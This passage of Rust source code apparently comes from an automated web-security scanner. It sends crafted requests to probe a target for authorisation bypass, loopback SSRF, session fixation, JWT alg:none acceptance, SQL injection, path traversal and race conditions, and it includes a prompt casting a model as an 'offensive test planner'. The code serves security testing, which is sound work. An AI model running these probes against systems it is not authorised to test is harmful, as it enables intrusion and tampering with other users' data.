                },
                finding,
            )));
        }
    }
    Ok(None)
}

fn extract_substituted_param_values(pattern: &str, probe_path: &str) -> Vec<String> {
    let pat_clean = pattern.split('?').next().unwrap_or(pattern);
    let probe_clean = probe_path.split('?').next().unwrap_or(probe_path);
    let pat_segs: Vec<&str> = pat_clean.split('/').filter(|s| !s.is_empty()).collect();
    let probe_segs: Vec<&str> = probe_clean.split('/').filter(|s| !s.is_empty()).collect();
    let mut vals = Vec::new();
    for (p, v) in pat_segs.iter().zip(probe_segs.iter()) {
        let is_param = p.starts_with(':')
            || (p.starts_with('{') && p.ends_with('}'))
            || (p.starts_with('<') && p.ends_with('>'))
            || (p.starts_with('[') && p.ends_with(']'))
            || *p == "*";
        if is_param && !v.is_empty() && v != p {
            vals.push((*v).to_string());
        }
    }
    vals
}

fn is_trivial_generic_body(body: &str) -> bool {
    let trimmed = body.trim();
    if trimmed.is_empty() {
        return true;
    }
    let Ok(val) = serde_json::from_str::<serde_json::Value>(trimmed) else {
        return trimmed.len() <= 4;
    };
    fn is_empty_json(v: &serde_json::Value) -> bool {
        match v {
            serde_json::Value::Null | serde_json::Value::Bool(_) => true,
            serde_json::Value::Number(n) => n.as_i64() == Some(0) || n.as_u64() == Some(0),
            serde_json::Value::String(s) => {
                let l = s.trim().to_ascii_lowercase();
                l.is_empty() || matches!(l.as_str(), "ok" | "success" | "true" | "empty")
            }
            serde_json::Value::Array(arr) => arr.is_empty() || arr.iter().all(is_empty_json),
            serde_json::Value::Object(map) => map.is_empty() || map.values().all(is_empty_json),
        }
    }
    is_empty_json(&val)
}

fn is_verified_bola_victim_leak(
    pattern: &str,
    probe_path: &str,
    owner_body: &str,
    cross_body: &str,
    actor_a_id: Option<&str>,
    owner_b_id: Option<&str>,
) -> bool {
    let owner_t = owner_body.trim();
    let cross_t = cross_body.trim();
    if owner_t.is_empty() || cross_t.is_empty() {
        return false;
    }
    if cross_t == owner_t {
        return !is_trivial_generic_body(owner_t);
    }

    // Distinct bodies: only flag BOLA if Actor A's response actually contains a victim-specific
    // identifier (Actor B's distinct owner id or a dynamic substituted victim parameter value
    // that also appears in Actor B's response and is distinct from Actor A's id).
    let distinct_owner_leak = owner_b_id.is_some_and(|oid| {
        oid.len() >= 2
            && actor_a_id != Some(oid)
            && owner_t.contains(oid)
            && cross_t.contains(oid)
    });
    if distinct_owner_leak {
        return true;
    }

    let dynamic_params = extract_substituted_param_values(pattern, probe_path);
    let victim_param_leak = dynamic_params.iter().any(|val| {
        val.len() >= 3
            && actor_a_id != Some(val.as_str())
            && owner_t.contains(val.as_str())
            && cross_t.contains(val.as_str())
    });
    if victim_param_leak {
        // Guard: if cross_t explicitly scopes to actor_a_id and doesn't leak owner_b_id, treat as user-scoped
        let scoped_to_actor_a = actor_a_id.is_some_and(|aid| {
            aid.len() >= 2
                && owner_b_id != Some(aid)
                && cross_t.contains(aid)
                && !owner_t.contains(aid)
        });
        if scoped_to_actor_a {
            return false;
        }
        return true;
    }

    false
}

fn probe_candidate_route(
    root: &Path,
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    actor_b_header: &str,
    sample_id: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<(RouteProbeSummary, Option<Finding>)> {
    let actor_a_id = extract_actor_identifier(actor_a_header);
    let owner_id = extract_actor_identifier(actor_b_header);
    let lower_pat = candidate.pattern.to_ascii_lowercase();

    // 1. GraphQL Query & Mutation BOLA Oracle
    if candidate.method == "POST" && lower_pat.contains("graphql") {
        if let Some((summary, finding)) = try_graphql_bola_oracle(
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            sample_id,
            harvested,
            title_override,
        )? {
            return Ok((summary, Some(finding)));
        }
        return Ok((
            RouteProbeSummary {
                method: "POST".to_string(),
                path: candidate.probe_path.clone(),
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: None,
                owner_status: None,
                verdict: "not_reproduced",
                oracle: "graphql_bola",
            },
            None,
        ));
    }

    // 2. OAuth / SSO Callback CSRF Oracle
    if candidate.method == "GET"
        && (lower_pat.contains("oauth") || lower_pat.contains("saml") || lower_pat.contains("sso"))
        && lower_pat.contains("callback")
    {
        if let Some((summary, finding)) = try_oauth_callback_csrf_oracle(
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            title_override,
        )? {
            return Ok((summary, Some(finding)));
        }
    }

    // 2.5 Webhook HMAC replay oracle (runs before the SSRF preview block, which also matches `webhook` patterns)
    if candidate.method == "POST"
        && (lower_pat.contains("webhook") || lower_pat.contains("/hook") || lower_pat.contains("callback"))
        && let Some((summary, finding)) =
            try_webhook_replay_oracle(address, candidate, harvested, title_override)?
    {
        return Ok((summary, Some(finding)));
    }

    // 2.6 Race-condition / double-spend oracle on financial/inventory mutation endpoints
    if candidate.method == "POST"
        && (lower_pat.contains("withdraw")
            || lower_pat.contains("payment")
            || lower_pat.contains("transfer")
            || lower_pat.contains("redeem")
            || lower_pat.contains("checkout")
            || lower_pat.contains("purchase")
            || lower_pat.contains("coupon")
            || lower_pat.contains("spend")
            || lower_pat.contains("debit"))
        && let Some((summary, finding)) =
            try_race_double_spend_oracle(address, candidate, actor_a_header, title_override)?
    {
        return Ok((summary, Some(finding)));
    }

    // 2.7 Cookie-authenticated CSRF oracle on account/profile state-changing endpoints
    if matches!(candidate.method.as_str(), "POST" | "PATCH" | "PUT")
        && let Some((summary, finding)) =
            try_cookie_csrf_oracle(address, candidate, harvested, title_override)?
    {
        return Ok((summary, Some(finding)));
    }

    // 3. Path Traversal Oracle on file/path-serving GET routes
    if candidate.method == "GET"
        && candidate.has_param
        && (lower_pat.contains("<path:")
            || lower_pat.contains("file")
            || lower_pat.contains("download")
            || lower_pat.contains("asset"))
        && let Some((summary, finding)) =
            try_path_traversal_oracle(root, address, candidate, actor_a_header, title_override)?
    {
        return Ok((summary, Some(finding)));
    }

    // 3.5 SQLi error/boolean differential oracle on query/filter-like GET endpoints
    if candidate.method == "GET"
        && (lower_pat.contains("analytics")
            || lower_pat.contains("events")
            || lower_pat.contains("search")
            || lower_pat.contains("report")
            || lower_pat.contains("export")
            || lower_pat.contains("filter")
            || lower_pat.contains("logs"))
        && let Some((summary, finding)) =
            try_sqli_differential_oracle(address, candidate, actor_a_header, harvested, title_override)?
    {
        return Ok((summary, Some(finding)));
    }

    // 4. Nested Parent/Child Scope Invariant Drift Oracle
    if candidate.method == "GET"
        && count_route_params(&candidate.pattern) >= 2
        && (lower_pat.contains("workspace")
            || lower_pat.contains("project")
            || lower_pat.contains("org")
            || lower_pat.contains("tenant"))
        && let Some((summary, finding)) = try_nested_invariant_drift_oracle(
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            harvested,
            title_override,
        )?
    {
        return Ok((summary, Some(finding)));
    }

    // 4.5 Chained opaque cursor/token cross-tenant BOLA oracle (uses runtime-minted tokens)
    if candidate.method == "GET"
        && count_route_params(&candidate.pattern) >= 2
        && let Some((summary, finding)) =
            try_chained_cursor_bola_oracle(address, candidate, actor_a_header, harvested, title_override)?
    {
        return Ok((summary, Some(finding)));
    }

    // 5. Safe loopback-only POST/PUT SSRF preview check (never targets anything outside loopback `address`)
    let is_preview_ssrf = matches!(candidate.method.as_str(), "POST" | "PUT")
        && !candidate.has_param
        && (lower_pat.contains("preview")
            || lower_pat.contains("fetch")
            || lower_pat.contains("test")
            || lower_pat.contains("webhook")
            || lower_pat.contains("proxy"));
    if is_preview_ssrf {
        let payload = format!(r#"{{"url":"http://{address}/internal/secrets"}}"#);
        let cross_request = build_wire_request(
            &candidate.method,
            address,
            &candidate.probe_path,
            Some(actor_a_header),
            Some(&payload),
        )?;
        let owner_request = build_wire_request(
            &candidate.method,
            address,
            &candidate.probe_path,
            Some(actor_b_header),
            Some(&payload),
        )?;
        let owner_response = replay_request(address, &owner_request)?;
        let cross_response = replay_request(address, &cross_request)?;
        let owner_status = http_status(&owner_response);
        let cross_status = http_status(&cross_response);
        let cross_body = http_body(&cross_response).trim();

        if cross_status == Some(200) && !cross_body.is_empty() && body_looks_sensitive(cross_body) {
            let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                format!(
                    "Loopback SSRF / secret exposure on {} {}",
                    candidate.method, candidate.probe_path
                )
            });
            let finding = Finding {
                title,
                request: cross_request,
                response: cross_response,
                source: candidate.source.clone(),
                line: candidate.line,
                severity: Some("high".to_string()),
                category: Some("ssrf".to_string()),
                evidence_refs: Vec::new(),
                chain_setup: Vec::new(),
                retest: Some(RetestTarget {
                    address,
                    owner_request,
                }),
            };
            return Ok((
                RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: "exposed",
                    oracle: "ssrf",
                },
                Some(finding),
            ));
        }
        // 5.5 Redirect-hop SSRF: direct internal URL is denied, but a harvested public redirect
        // endpoint is followed into internal-only targets (uses the real target `address` port).
        if !harvested.redirect_paths.is_empty() && !matches!(cross_status, Some(200)) {
            for redirect_path in harvested.redirect_paths.iter().take(3) {
                let hop_payload = format!(r#"{{"url":"http://{address}{redirect_path}"}}"#);
                let hop_req = build_wire_request(
                    &candidate.method,
                    address,
                    &candidate.probe_path,
                    Some(actor_a_header),
                    Some(&hop_payload),
                )?;
                let hop_resp = replay_request(address, &hop_req)?;
                if http_status(&hop_resp) != Some(200) {
                    continue;
                }
                let hop_body = http_body(&hop_resp).trim();
                if hop_body.is_empty() || !body_looks_sensitive(hop_body) {
                    continue;
                }
                let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                    format!(
                        "Redirect-hop SSRF on {} {}: public redirect {redirect_path} chains into internal-only secrets",
                        candidate.method, candidate.probe_path
                    )
                });
                let finding = Finding {
                    title,
                    request: hop_req,
                    response: hop_resp,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("ssrf_redirect_hop".to_string()),
                    evidence_refs: Vec::new(),
                    chain_setup: Vec::new(),
                    retest: Some(RetestTarget {
                        address,
                        owner_request: owner_request.clone(),
                    }),
                };
                return Ok((
                    RouteProbeSummary {
                        method: candidate.method.clone(),
                        path: candidate.probe_path.clone(),
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: Some(200),
                        owner_status,
                        verdict: "exposed",
                        oracle: "ssrf_redirect_hop",
                    },
                    Some(finding),
                ));
            }
        }

        return Ok((
            RouteProbeSummary {
                method: candidate.method.clone(),
                path: candidate.probe_path.clone(),
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: cross_status,
                owner_status,
                verdict: if matches!(cross_status, Some(401 | 403 | 404)) {
                    "blocked"
                } else {
                    "not_reproduced"
                },
                oracle: "ssrf",
            },
            None,
        ));
    }

    // 6. Multi-method Cross-Account BOLA Oracle (GET / POST / PATCH / PUT / DELETE)
    let is_mutation_method = matches!(candidate.method.as_str(), "POST" | "PATCH" | "PUT" | "DELETE");
    let paths_to_try = candidate_probe_paths(candidate, owner_id.as_deref(), sample_id, harvested);
    let mut last_summary = RouteProbeSummary {
        method: candidate.method.clone(),
        path: candidate.probe_path.clone(),
        source: candidate.source.clone(),
        line: candidate.line,
        cross_user_status: None,
        owner_status: None,
        verdict: "not_reproduced",
        oracle: if is_mutation_method { "bola_mutation" } else { "bola" },
    };

    for probe_path in paths_to_try {
        if is_mutation_method {
            // Capture pre-mutation body via GET (if supported) so we can cleanly restore owner state
            let pre_get_body = build_wire_request("GET", address, &probe_path, Some(actor_b_header), None)
                .ok()
                .and_then(|req| replay_request(address, &req).ok())
                .and_then(|resp| {
                    (http_status(&resp) == Some(200))
                        .then(|| extract_json_string_field(http_body(&resp).trim(), "body"))
                        .flatten()
                });

            let allows_body = matches!(candidate.method.as_str(), "POST" | "PUT" | "PATCH");
            let owner_noop_payload = "{}";
            let probe_write_payload = r#"{"body":"august-bola-mutation-probe"}"#;
            let owner_request = build_wire_request(
                &candidate.method,
                address,
                &probe_path,
                Some(actor_b_header),
                allows_body.then_some(owner_noop_payload),
            )?;
            let unauth_request = build_wire_request(
                &candidate.method,
                address,
                &probe_path,
                None,
                allows_body.then_some(probe_write_payload),
            )?;
            let cross_request = build_wire_request(
                &candidate.method,
                address,
                &probe_path,
                Some(actor_a_header),
                allows_body.then_some(probe_write_payload),
            )?;

            let owner_response = replay_request(address, &owner_request)?;
            let owner_status = http_status(&owner_response);
            if owner_status == Some(404) {
                last_summary = RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: probe_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: None,
                    owner_status,
                    verdict: "not_found",
                    oracle: "bola_mutation",
                };
                continue;
            }

            let unauth_status = replay_request(address, &unauth_request)
                .ok()
                .and_then(|r| http_status(&r));
            let cross_response = replay_request(address, &cross_request)?;
            let cross_status = http_status(&cross_response);
            let owner_body = http_body(&owner_response).trim();
            let cross_body = http_body(&cross_response).trim();

            // Restore original body if we mutated owner's document and verify rollback succeeded
            let mut evidence_refs = Vec::new();
            if allows_body
                && let Some(orig) = &pre_get_body
            {
                let restore_json = serde_json::json!({ "body": orig }).to_string();
                let rb = execute_verified_rollback(
                    address,
                    &candidate.method,
                    &probe_path,
                    Some(actor_b_header),
                    Some(&restore_json),
                    "cross-account mutation BOLA check",
                );
                if let Some(warn) = rb.warning {
                    evidence_refs.push(EvidenceRef {
                        tx_id: 0,
                        role: EvidenceRole::Supporting,
                        note: warn,
                    });
                }
            }

            // Strict guard: cross-account mutation BOLA only applies to object-targeted routes
            // (path params identify the victim object) where Actor A actually mutated Actor B's
            // resource rather than their own user-scoped resource.
            let mutation_scoped_to_self = owner_body != cross_body
                && actor_a_id.as_deref().is_some_and(|aid| {
                    aid.len() >= 2
                        && owner_id.as_deref() != Some(aid)
                        && cross_body.contains(aid)
                        && !owner_body.contains(aid)
                })
                && !owner_id
                    .as_deref()
                    .is_some_and(|oid| oid.len() >= 2 && cross_body.contains(oid));
            if candidate.has_param
                && owner_status == Some(200)
                && cross_status == Some(200)
                && !cross_body.is_empty()
                && !mutation_scoped_to_self
                && matches!(unauth_status, Some(401 | 403))
            {
                let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                    format!(
                        "Cross-account mutation BOLA on {} {probe_path}",
                        candidate.method
                    )
                });
                let finding = Finding {
                    title,
                    request: cross_request,
                    response: cross_response,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("bola_mutation".to_string()),
                    evidence_refs,
                    chain_setup: Vec::new(),
                    retest: Some(RetestTarget {
                        address,
                        owner_request,
                    }),
                };
                return Ok((
                    RouteProbeSummary {
                        method: candidate.method.clone(),
                        path: probe_path,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: cross_status,
                        owner_status,
                        verdict: "exposed",
                        oracle: "bola_mutation",
                    },
                    Some(finding),
                ));
            }

            // 7. If cross-account mutation was properly blocked (403), test self-target Mass Assignment!
            if (lower_pat.contains("profile")
                || lower_pat.contains("account")
                || lower_pat.contains("user")
                || lower_pat.contains("settings"))
                && let Some((ma_summary, ma_finding)) =
                    try_mass_assignment_oracle(address, candidate, actor_a_header, title_override)?
            {
                return Ok((ma_summary, Some(ma_finding)));
            }

            return Ok((
                RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: probe_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: if matches!(cross_status, Some(401 | 403 | 404)) && owner_status == Some(200) {
                        "blocked"
                    } else {
                        "not_reproduced"
                    },
                    oracle: "bola_mutation",
                },
                None,
            ));
        }

        let cross_request = build_wire_request("GET", address, &probe_path, Some(actor_a_header), None)?;
        let owner_request = build_wire_request("GET", address, &probe_path, Some(actor_b_header), None)?;
        let unauth_request = build_wire_request("GET", address, &probe_path, None, None)?;

        let owner_response = replay_request(address, &owner_request)?;
        let cross_response = replay_request(address, &cross_request)?;
        let owner_status = http_status(&owner_response);
        let cross_status = http_status(&cross_response);

        if owner_status == Some(404) && cross_status == Some(404) {
            last_summary = RouteProbeSummary {
                method: "GET".to_string(),
                path: probe_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: cross_status,
                owner_status,
                verdict: "not_found",
                oracle: "bola",
            };
            continue;
        }

        // 8. If standard header auth returned 401, test JWT alg:none / unsigned token acceptance
        if owner_status == Some(401)
            && cross_status == Some(401)
            && (lower_pat.contains("jwt")
                || lower_pat.contains("token")
                || lower_pat.contains("profile")
                || lower_pat.contains("auth")
                || http_body(&owner_response).to_ascii_lowercase().contains("token"))
            && let Some((jwt_summary, jwt_finding)) =
                try_jwt_alg_none_oracle(address, candidate, &probe_path, harvested, title_override)?
        {
            return Ok((jwt_summary, Some(jwt_finding)));
        }

        if owner_status == Some(200) && cross_status == Some(200) {
            let owner_body = http_body(&owner_response).trim();
            let cross_body = http_body(&cross_response).trim();
            if owner_body.is_empty() || cross_body.is_empty() {
                return Ok((
                    RouteProbeSummary {
                        method: "GET".to_string(),
                        path: probe_path,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: cross_status,
                        owner_status,
                        verdict: "empty_200_skipped",
                        oracle: "bola",
                    },
                    None,
                ));
            }

            // Always run an anonymous baseline check to prevent false positives on public endpoints (e.g. /health).
            let unauth_same_200 = replay_request(address, &unauth_request)
                .ok()
                .is_some_and(|resp| {
                    http_status(&resp) == Some(200) && http_body(&resp).trim() == owner_body
                });

            if unauth_same_200 {
                let sensitive_path_or_body = body_looks_sensitive(owner_body)
                    || probe_path.to_ascii_lowercase().contains("secret")
                    || probe_path.to_ascii_lowercase().contains("internal")
                    || probe_path.to_ascii_lowercase().contains("draft")
                    || probe_path.to_ascii_lowercase().contains("admin");
                if is_public_health_like(&probe_path) || !sensitive_path_or_body {
                    return Ok((
                        RouteProbeSummary {
                            method: "GET".to_string(),
                            path: probe_path,
                            source: candidate.source.clone(),
                            line: candidate.line,
                            cross_user_status: cross_status,
                            owner_status,
                            verdict: "public_endpoint_skipped",
                            oracle: "public_guard",
                        },
                        None,
                    ));
                }
                let title = title_override
                    .map(ToString::to_string)
                    .unwrap_or_else(|| {
                        format!("Unauthenticated sensitive data exposure on GET {probe_path}")
                    });
                let finding = Finding {
                    title,
                    request: unauth_request,
                    response: cross_response,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("unauthenticated_exposure".to_string()),
                    evidence_refs: Vec::new(),
                    chain_setup: Vec::new(),
                    retest: Some(RetestTarget {
                        address,
                        owner_request,
                    }),
                };
                return Ok((
                    RouteProbeSummary {
                        method: "GET".to_string(),
                        path: probe_path,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: cross_status,
                        owner_status,
                        verdict: "exposed",
                        oracle: "unauthenticated_exposure",
                    },
                    Some(finding),
                ));
            }

            // Strict victim-leak guard: only label cross-account BOLA when the probe targets a
            // victim object (path params) AND the response body provably leaks victim data rather
            // than returning each caller's own user-scoped data or trivial empty JSON.
            let victim_leak = is_verified_bola_victim_leak(
                &candidate.pattern,
                &probe_path,
                owner_body,
                cross_body,
                actor_a_id.as_deref(),
                owner_id.as_deref(),
            );
            if candidate.has_param && victim_leak {
                let title = title_override
                    .map(ToString::to_string)
                    .unwrap_or_else(|| {
                        format!("Cross-account authorization bypass on GET {probe_path}")
                    });
                let finding = Finding {
                    title,
                    request: cross_request,
                    response: cross_response,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("bola".to_string()),
                    evidence_refs: Vec::new(),
                    chain_setup: Vec::new(),
                    retest: Some(RetestTarget {
                        address,
                        owner_request,
                    }),
                };
                return Ok((
                    RouteProbeSummary {
                        method: "GET".to_string(),
                        path: probe_path,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        cross_user_status: cross_status,
                        owner_status,
                        verdict: "exposed",
                        oracle: "bola",
                    },
                    Some(finding),
                ));
            }
            return Ok((
                RouteProbeSummary {
                    method: "GET".to_string(),
                    path: probe_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: "user_scoped_200",
                    oracle: "bola",
                },
                None,
            ));
        }

        let verdict = match (cross_status, owner_status) {
            (Some(401 | 403 | 404), Some(200)) => "blocked",
            (Some(401 | 403), Some(401 | 403)) => "blocked",
            _ => "not_reproduced",
        };
        return Ok((
            RouteProbeSummary {
                method: "GET".to_string(),
                path: probe_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: cross_status,
                owner_status,
                verdict,
                oracle: "bola",
            },
            None,
        ));
    }

    Ok((last_summary, None))
}

fn route_attack_priority(r: &DiscoveredRoute) -> u8 {
    if is_public_health_like(&r.pattern) {
        return 9;
    }
    let lower = r.pattern.to_ascii_lowercase();
    if r.sibling_rbac_outlier {
        return 0;
    }
    if r.has_param
        || lower.contains("graphql")
        || lower.contains("oauth")
        || lower.contains("jwt")
        || lower.contains("preview")
        || lower.contains("webhook")
        || lower.contains("profile")
        || lower.contains("admin")
        || lower.contains("internal")
    {
        return 1;
    }
    5
}

#[allow(clippy::too_many_arguments)]
pub fn run_attack(
    root: &Path,
    address: SocketAddr,
    explicit_path: Option<&str>,
    actor_a_header: &str,
    actor_b_header: &str,
    source_arg: Option<&str>,
    title_override: Option<&str>,
    sample_id: &str,
    changed_since: Option<&str>,
    max_routes: usize,
    credentials: Option<&Credentials>,
    offline: bool,
) -> Result<AttackOutcome> {
    let canonical_root = root.canonicalize().context("Cannot resolve project root")?;

    let candidates: Vec<DiscoveredRoute> = if let Some(route_path) = explicit_path {
        let (source_rel, source_line) =
            parse_source_arg(&canonical_root, source_arg, route_path)?;
        vec![DiscoveredRoute {
            method: "GET".to_string(),
            pattern: route_path.to_string(),
            probe_path: route_path.to_string(),
            framework: "explicit",
            source: source_rel,
            line: source_line,
            has_param: true,
            has_auth_hint: false,
            sibling_rbac_outlier: false,
        }]
    } else {
        let changed_filter = match changed_since {
            Some(base_ref) => Some(changed_files_since(&canonical_root, base_ref)?),
            None => None,
        };
        let surface = discover_surface(&canonical_root, sample_id, changed_filter.as_ref())?;
        let mut eligible: Vec<DiscoveredRoute> = surface
            .routes
            .into_iter()
            .filter(|r| matches!(r.method.as_str(), "GET" | "POST" | "PATCH" | "PUT" | "DELETE"))
            .collect();
        eligible.sort_by_key(route_attack_priority);
        eligible.into_iter().take(max_routes.max(1)).collect()
    };

    if candidates.is_empty() {
        return Ok(AttackOutcome {
            exposed: false,
            routes_discovered: 0,
            routes_probed: 0,
            exposed_count: 0,
            primary_finding_path: None,
            findings_list_path: None,
            model_note: None,
            probes: Vec::new(),
            findings: Vec::new(),
            summary: "No matching HTTP routes discovered to probe.".to_string(),
            regression_scripts: Vec::new(),
        });
    }

    let actor_a_id = extract_actor_identifier(actor_a_header);
    let owner_b_id = extract_actor_identifier(actor_b_header);
    let mut harvested = harvest_context_from_sources(
        &canonical_root,
        &candidates,
        actor_a_id.as_deref(),
        owner_b_id.as_deref(),
    );

    // --- Chained-exploit priming: capture session cookies (session fixation probe) and mint
    // opaque cursors/tokens before the probe loop so chained oracles can replay them. ---
    let mut primed_findings = Vec::new();
    {
        let actor_a_id_string = actor_a_id.clone().unwrap_or_default();

        // 1. Session fixation probe: login-like endpoints that accept a caller-selected session id
        for c in &candidates {
            if c.method != "POST" {
                continue;
            }
            let lp = c.pattern.to_ascii_lowercase();
            if !(lp.contains("login") || lp.contains("/session")) || lp.contains("logout") {
                continue;
            }
            let uniq = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_secs() % 1_000_000)
                .unwrap_or(0);
            let sid = format!("augustsess{uniq}");
            let payload = format!(
                r#"{{"user":"{id}","username":"{id}","email":"{id}","session_id":"{sid}","sid":"{sid}","password":"august-invalid-credential"}}"#,
                id = actor_a_id_string
            );
            let Ok(login_req) = build_wire_request("POST", address, &c.probe_path, Some(actor_a_header), Some(&payload)) else {
                continue;
            };
            let Ok(login_resp) = replay_request(address, &login_req) else {
                continue;
            };
            if !matches!(http_status(&login_resp), Some(200..=299)) {
                continue;
            }
            let header_zone = login_resp.split("\r\n\r\n").next().unwrap_or("");
            let mut captured: Vec<(String, String)> = Vec::new();
            for line in header_zone.lines() {
                let lower_line = line.to_ascii_lowercase();
                if lower_line.starts_with("set-cookie:")
                    && let Some(rest) = line.split_once(':').map(|(_, v)| v)
                    && let Some(pair) = rest.trim().split(';').next()
                    && let Some((name, value)) = pair.split_once('=')
                {
                    captured.push((name.trim().to_string(), value.trim().to_string()));
                }
            }
            if captured.is_empty() {
                continue;
            }
            for pair in &captured {
                if !harvested.session_cookies.contains(pair) {
                    harvested.session_cookies.push(pair.clone());
                }
            }
            if !harvested.login_requests.contains(&login_req) {
                harvested.login_requests.push(login_req.clone());
            }

            // Verify fixation: the server must echo the caller-selected session id verbatim in
            // Set-Cookie (not rotate to a fresh random id), AND a cookie-only request on an
            // auth-required route must succeed while the identical anonymous request is denied.
            let echoed_caller_sid = captured.iter().any(|(_, v)| v == &sid);
            let cookie_joined = harvested
                .session_cookies
                .iter()
                .map(|(k, v)| format!("{k}={v}"))
                .collect::<Vec<_>>()
                .join("; ");
            let mut fixation_verified = false;
            let mut fixation_baseline_req: Option<String> = None;
            if echoed_caller_sid {
                for gc in candidates
                    .iter()
                    .filter(|g| g.method == "GET" && !g.has_param && !is_public_health_like(&g.probe_path))
                    .take(6)
                {
                    let Ok(anon_req) = build_wire_request("GET", address, &gc.probe_path, None, None) else {
                        continue;
                    };
                    let anon_status = replay_request(address, &anon_req)
                        .ok()
                        .and_then(|r| http_status(&r));
                    if !matches!(anon_status, Some(401 | 403)) {
                        continue;
                    }
                    let cookie_status = build_wire_request_with_headers(
                        "GET",
                        address,
                        &gc.probe_path,
                        &[("Cookie", cookie_joined.as_str())],
                        None,
                    )
                    .ok()
                    .and_then(|r| replay_request(address, &r).ok())
                    .and_then(|r| http_status(&r));
                    if matches!(cookie_status, Some(200..=299)) {
                        fixation_verified = true;
                        fixation_baseline_req = Some(anon_req);
                        break;
                    }
                }
            }

            if fixation_verified {
                let fixation_finding = Finding {
                    title: format!(
                        "Session fixation on POST {}: caller-selected session id accepted without credential verification and never rotated",
                        c.probe_path
                    ),
                    request: login_req.clone(),
                    response: login_resp.clone(),
                    source: c.source.clone(),
                    line: c.line,
                    severity: Some("high".to_string()),
                    category: Some("session_fixation".to_string()),
                    evidence_refs: Vec::new(),
                    chain_setup: Vec::new(),
                    retest: Some(RetestTarget {
                        address,
                        owner_request: fixation_baseline_req.unwrap_or(login_req),
                    }),
                };
                primed_findings.push(fixation_finding);
            }
            break;
        }

        // 2. Opaque cursor/token minting on token-creation endpoints (chained cross-tenant replay)
        for c in &candidates {
            if c.method != "POST" {
                continue;
            }
            let lp = c.pattern.to_ascii_lowercase();
            if !(lp.contains("token") || lp.contains("api-key") || lp.contains("apikey") || lp.contains("cursor")) {
                continue;
            }
            if lp.contains("login") || lp.contains("/session") {
                continue;
            }
            let tenant = actor_a_id
                .as_deref()
                .and_then(|id| harvested.actor_tenants.get(id))
                .cloned()
                .or_else(|| harvested.slugs.first().cloned())
                .unwrap_or_else(|| "alpha".to_string());
            let mint_path = substitute_tenant_leaf_path(&c.pattern, &tenant, sample_id);
            let Ok(mint_req) = build_wire_request("POST", address, &mint_path, Some(actor_a_header), Some("{}")) else {
                continue;
            };
            let Ok(mint_resp) = replay_request(address, &mint_req) else {
                continue;
            };
            if !matches!(http_status(&mint_resp), Some(200..=299)) {
                continue;
            }
            let mint_body = http_body(&mint_resp).trim();
            let mut minted_any = false;
            for key in ["cursor", "token", "api_key", "apikey", "access_token", "key"] {
                if let Some(tok) = extract_json_string_field(mint_body, key)
                    && tok.len() >= 8
                    && tok.len() <= 256
                    && !harvested.minted_tokens.contains(&tok)
                {
                    harvested.minted_tokens.push(tok);
                    minted_any = true;
                }
            }
            if minted_any && !harvested.mint_requests.contains(&mint_req) {
                harvested.mint_requests.push(mint_req);
            }
        }
    }

    let model_note = if !offline
        && let Some(creds) = credentials
    {
        let route_summary = candidates
            .iter()
            .take(8)
            .map(|r| format!("{} {} ({}:{}, auth_hint={})", r.method, r.probe_path, r.source, r.line, r.has_auth_hint))
            .collect::<Vec<_>>()
            .join("; ");
        let prompt = format!(
            "Discovered candidate routes: {route_summary}. State in one short sentence which route is highest risk for cross-account BOLA or SSRF between Actor A and Owner B."
        );
        call_cybercart_completion(
            creds,
            "august-cybercart-flash",
            "You are August Cyber's offensive test planner. Reply in one concise plain-English sentence with no markdown.",
            &prompt,
            140,
        )
        .ok()
    } else {
        None
    };

    let routes_discovered = candidates.len();
    let mut probes = Vec::new();
    let mut findings = Vec::new();
    for primed in primed_findings {
        append_trajectory(
            &canonical_root,
            "exploit_verified",
            &primed,
            Some(200),
            Some(200),
            None,
        )?;
        findings.push(primed);
    }

    for (idx, candidate) in candidates.iter().enumerate() {
        let probe_res = probe_candidate_route(
            &canonical_root,
            address,
            candidate,
            actor_a_header,
            actor_b_header,
            sample_id,
            &harvested,
            title_override,
        );
        let (probe_summary, maybe_finding) = match probe_res {
            Ok(pair) => pair,
            Err(err) => {
                let msg = format!("{err:#}");
                if idx == 0 && msg.contains("Cannot connect to local target") {
                    return Err(err);
                }
                eprintln!(
                    "august: warning: skipping {} {} after probe error: {}",
                    candidate.method, candidate.probe_path, msg
                );
                probes.push(RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: None,
                    owner_status: None,
                    verdict: "probe_error",
                    oracle: "error",
                });
                continue;
            }
        };
